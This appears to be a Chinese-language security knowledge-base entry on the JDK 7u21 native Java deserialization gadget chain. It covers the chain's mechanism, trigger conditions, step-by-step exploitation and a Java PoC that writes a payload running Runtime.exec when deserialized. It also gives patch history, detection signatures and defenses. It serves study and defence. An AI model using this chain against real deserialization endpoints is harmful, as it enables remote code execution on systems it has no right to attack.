---
id: web-java-deser-jdk7u21-linkedhashset-annotationinvocationhandler-templatesimpl
title: JDK7u21 原生 gadget 链：LinkedHashSet + AnnotationInvocationHandler 动态代理 equals 触发 TemplatesImpl 加载恶意字节码
type: scenario
domain: web
path: web/java/deserialization/jdk
technique: jdk7u21-linkedhashset-annotationinvocationhandler-templatesimpl
tags:
- java
- deserialization
- jdk
- gadget
- templatesimpl
- annotationinvocationhandler
- linkedhashset
- hash-collision
- dynamic-proxy
- rce
cve: []
severity: critical
confidence: high
status: verified
affected_versions: JDK 7u21（7u25-b03 修复）
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V904
  verified_at: '2026-11-17T13:50:19+08:00'
  notes: 已对照全文与16张图片核对：javassist/动态代理/hash碰撞(f5a5a608)/LinkedHashSet→HashSet.readObject→HashMap.put→proxy.equals→AnnotationInvocationHandler.equalsImpl→TemplatesImpl.getOutputProperties→defineClass→Runtime.exec 全链，PoC 代码与原文 exp 一致（set.add 顺序 templates 先、proxy 后；原文文字『Proxy 先添加』与代码不符，卡按代码/机制表述）。修复段核对：图11 明确 7u25-b03(2013-06-18) 修补方案、7u25-b01/7u25-b02 尚未修补，图10 为 7u80 构造器校验，图12-14 diff，图15/16 为 8u151 与 7u25 报错；affected_versions『JDK 7u21（7u25-b03 修复）』与原文标题+图11 一致，但正文原写『7u21 及之前』过窄，已改为『7u25-b03 之前（含 7u21 及 7u25-b01/b02）』。库内 grep jdk7u21 无其他同链卡（仅其他卡顺带提及），dedup 无 duplicate，dedup_review 成立；未复现。
url: /docs/web/java/deserialization/jdk/web-java-deser-jdk7u21-linkedhashset-annotationinvocationhandler-templatesimpl/
draft: false
kb_aliases:
- JDK7u21
- jdk7u21 反序列化
- LinkedHashSet TemplatesImpl
- AnnotationInvocationHandler equalsImpl
- f5a5a608 hash 碰撞
- JDK 原生反序列化链
- TemplatesImpl getOutputProperties
---

## 一句话结论

JDK 7u25-b03 之前（7u21 是该链的常用命名）的内置类可组成一条不依赖第三方库的原生反序列化链：反序列化 `LinkedHashSet` 时，`HashSet.readObject → HashMap.put` 会用后加入的 `Proxy`（动态代理 `Templates` 接口、handler 为 `AnnotationInvocationHandler`）与先加入的 `TemplatesImpl` 比较；借助 hash 碰撞字符串 `f5a5a608`（`hashCode()==0`）让两者桶哈希相等，触发 `proxy.equals(templates)` → `AnnotationInvocationHandler.equalsImpl` 反射调用 `TemplatesImpl.getOutputProperties()` → `newTransformer/defineTransletClasses` → `ClassLoader.defineClass` 加载攻击者字节码，静态初始化中的 `Runtime.exec` 随即执行。

## 原理

- **命令执行载体 TemplatesImpl**：`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` 的 `getOutputProperties()`/`newTransformer()` 会走到 `getTransletInstance → defineTransletClasses`，把 `_bytecodes` 里的字节码交给 `ClassLoader.defineClass` 后 `newInstance`；构建恶意 TemplatesImpl 的条件：`_name != null`、`_class == null`、`_bytecodes` 为 `AbstractTranslet` 子类的字节码（恶意代码写在静态方法/构造方法中）、`_tfactory` 为带 `getExternalExtensionsMap()` 的 `TransformerFactoryImpl`（SecurityManager 场景还需设置 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.DESERIALIZE_TRANSLET=true`）。用 javassist 动态生成 `AbstractTranslet` 子类并在静态初始化器中插入 `Runtime.getRuntime().exec(...)`，再反射写入上述字段。
- **触发方法链**：`sun.reflect.annotation.AnnotationInvocationHandler` 是 `InvocationHandler`，`invoke` 在方法名为 `equals` 且参数为 `Object` 时进入 `equalsImpl(o)`；`equalsImpl` 先 `type.isInstance(o)`，再遍历 `type` 的全部方法并 `memberMethod.invoke(o)`。因此令 `type=Templates.class`、`o` 为恶意 `TemplatesImpl` 实例，就会反射调用 `TemplatesImpl.getOutputProperties()`。
- **动态代理桥**：用该 handler 创建代理 `Templates` 接口的 Proxy 对象，调用 `proxy.equals(任意对象)` 会被分派到 `handler.invoke`，从而进入 `equalsImpl`。
- **反序列化入口 LinkedHashSet**：`LinkedHashSet` 是 `HashSet` 子类，`HashSet.readObject` 把每个元素 `map.put(e, PRESENT)`。`HashMap.put` 中与已有键比较的条件是 `e.hash == hash && ((k = e.key) == key || key.equals(k))`；要让 `key.equals(k)`（key 为后加入的 proxy，k 为先加入的 templates）执行，需要两者的桶哈希相等。使用 `hashCode()==0` 的字符串 `f5a5a608` 作为 `memberValues` 的键：`AnnotationInvocationHandler.hashCodeImpl` 对每个成员计算 `127 * key.hashCode() ^ memberValueHashCode`，键哈希为 0 时 proxy 的 hashCode 恰好等于 `TemplatesImpl` 的 hashCode，使 `e.hash == hash` 成立且 `k != key`，进入 `proxy.equals(templates)`。
- **Payload 组装顺序**：`map.put("f5a5a608", templates)` 后，`set.add(templates)`、`set.add(proxy)`（先 templates 后 proxy，保证反序列化时 proxy 是第二个元素并与已存在的 templates 比较）；序列化该 `LinkedHashSet` 即得到完整 payload。
- **为什么经典**：整条链只用 JDK 内置类（`LinkedHashSet`、`HashMap`、`AnnotationInvocationHandler`、`Proxy`、`TemplatesImpl`），不依赖 Commons Collections 等第三方库；同时展示 hash 碰撞、动态代理、反射、javassist、类加载等多个基础知识点的组合，是 Java 反序列化学习的典型链。

## 触发条件

- 目标存在 Java 原生反序列化入口（`ObjectInputStream.readObject`、RMI/JMX/HTTP 等接受序列化数据的组件），且输入可控。
- 运行环境为未修补的 JDK（7u25-b03 之前，含 7u21 以及原文指出的 7u25-b01/b02；7u25-b03 起修复，1.8.0_151 等新版本不可用；JDK 8 有独立的 8u20 链）。
- 目标程进程可加载 `TemplatesImpl`/`AnnotationInvocationHandler` 内部类（标准 JDK 自带；SecurityManager 场景需允许设置 `DESERIALIZE_TRANSLET` 或相应权限）。
- 序列化输入未经过 JEP 290 过滤器/白名单等限制。

## 利用步骤

1. 用 javassist 生成一个继承 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet` 的类，在静态初始化器（或构造方法）中插入命令执行代码，取得字节码。
2. 反射构造 `TemplatesImpl` 并设置 `_bytecodes`（恶意类字节码 + 占位 Foo 类字节码）、`_name`、`_tfactory=new TransformerFactoryImpl()`，确保 `_class==null`。
3. 创建 `HashMap`，放入 hash 碰撞键 `f5a5a608 → templates`。
4. 反射获取 `AnnotationInvocationHandler(Class, Map)` 构造器，以 `Templates.class` 与上述 map 实例化 handler；用 `Proxy.newProxyInstance(loader, templates.getClass().getInterfaces(), handler)` 创建代理。
5. 创建 `LinkedHashSet`，依次加入 `templates`、`proxy`，序列化为字节流（可写入文件）。
6. 把序列化数据投递到目标反序列化入口；`LinkedHashSet.readObject` 触发整条链，命令执行。
7. 本地验证：同一 JVM 内 `ObjectOutputStream`/`ObjectInputStream` 复现；用未修补的 7u21 验证成功、在已修补的 7u25/8u151 上观察异常（原文图15/16）以确认版本。

## PoC

最小结构（依原文 exp 精简；实际需 javassist 依赖生成恶意类）：

```java
// 1) 恶意 TemplatesImpl：_bytecodes 中的类为 AbstractTranslet 子类，
//    静态初始化器中 java.lang.Runtime.getRuntime().exec("open -a Calculator");
Object templates = Gadgets.createTemplatesImpl();

// 2) hash 碰撞键：f5a5a608.hashCode() == 0
String zeroHashCodeStr = "f5a5a608";
HashMap map = new HashMap();

// 3) AnnotationInvocationHandler(Templates.class, map) + 动态代理 Templates
Constructor<?> ctor = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler")
        .getDeclaredConstructors()[0];
ctor.setAccessible(true);
InvocationHandler handler = (InvocationHandler) ctor.newInstance(Templates.class, map);
Templates proxy = (Templates) Proxy.newProxyInstance(
        exp.class.getClassLoader(), templates.getClass().getInterfaces(), handler);

// 4) LinkedHashSet：先 templates 后 proxy；map 中放入碰撞键
LinkedHashSet set = new LinkedHashSet();
set.add(templates);
set.add(proxy);
map.put(zeroHashCodeStr, templates);

// 5) 序列化投递
new ObjectOutputStream(new FileOutputStream("payload.bin")).writeObject(set);
// 目标端 new ObjectInputStream(...).readObject() 触发
```

反序列化执行链：`LinkedHashSet.readObject → HashSet.readObject → HashMap.put(proxy) → proxy.hashCode/equals → AnnotationInvocationHandler.invoke → equalsImpl → TemplatesImpl.getOutputProperties → getTransletInstance → defineTransletClasses → defineClass/newInstance → Runtime.exec`。

## 变体与关联

- 关联 [[web-java-deserialization-jdk-8u20-beancontextsupport-native-chain]]：同为 JDK 原生链，8u20 用 `BeanContextSupport` 等类绕过修复，适用版本不同。
- 关联 [[web-java-deser-yso-spring1-spring2-methodinvoketypeprovider-templatesimpl]] 等 TemplatesImpl 载体链：命令执行载体相同，触发段为 Spring 类。
- 变体：`TemplatesImpl` 可换成其他命令执行载体；反序列化载体可换 `HashSet`/`HashMap`/`PriorityQueue` 等，但本链的 `LinkedHashSet + AnnotationInvocationHandler` 组合与 hash 碰撞键是 7u21 特有的。
- 修复细节（原文核对）：7u25-b03 在 `AnnotationInvocationHandler.readObject` 中把“非注解类型”分支从 `return` 改为抛 `InvalidObjectException`；后续版本在构造器校验 `type.isAnnotation()` 且仅实现 `Annotation` 接口，并用 `validateAnnotationMethods` 限制成员方法签名（禁止静态方法、要求零参数与受限返回类型）。不同版本报错位置不同（7u25 构造/校验处、8u151 反序列化处）。

## 检测与防御

- 检测：序列化流中出现 `java.util.LinkedHashSet`、`sun.reflect.annotation.AnnotationInvocationHandler`、`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` 组合；字符串常量 `f5a5a608`；反序列化异常堆栈含 `AnnotationInvocationHandler.readObject/equalsImpl`、`TemplatesImpl.defineTransletClasses`；`defineClass` 加载非预期类后 `Runtime.exec`。
- 防御：升级到 7u25-b03 以上/受支持 JDK；对反序列化入口启用 JEP 290 `ObjectInputFilter` 类型白名单（拒绝上述内部类）；避免反序列化不可信数据；WAF/RASP 对序列化流特征与 `AnnotationInvocationHandler` 做检测。
- 审计：排查使用原生 `ObjectInputStream` 的接口（RMI/JMX/HTTP 反序列化组件），确认是否已加过滤与版本基线。
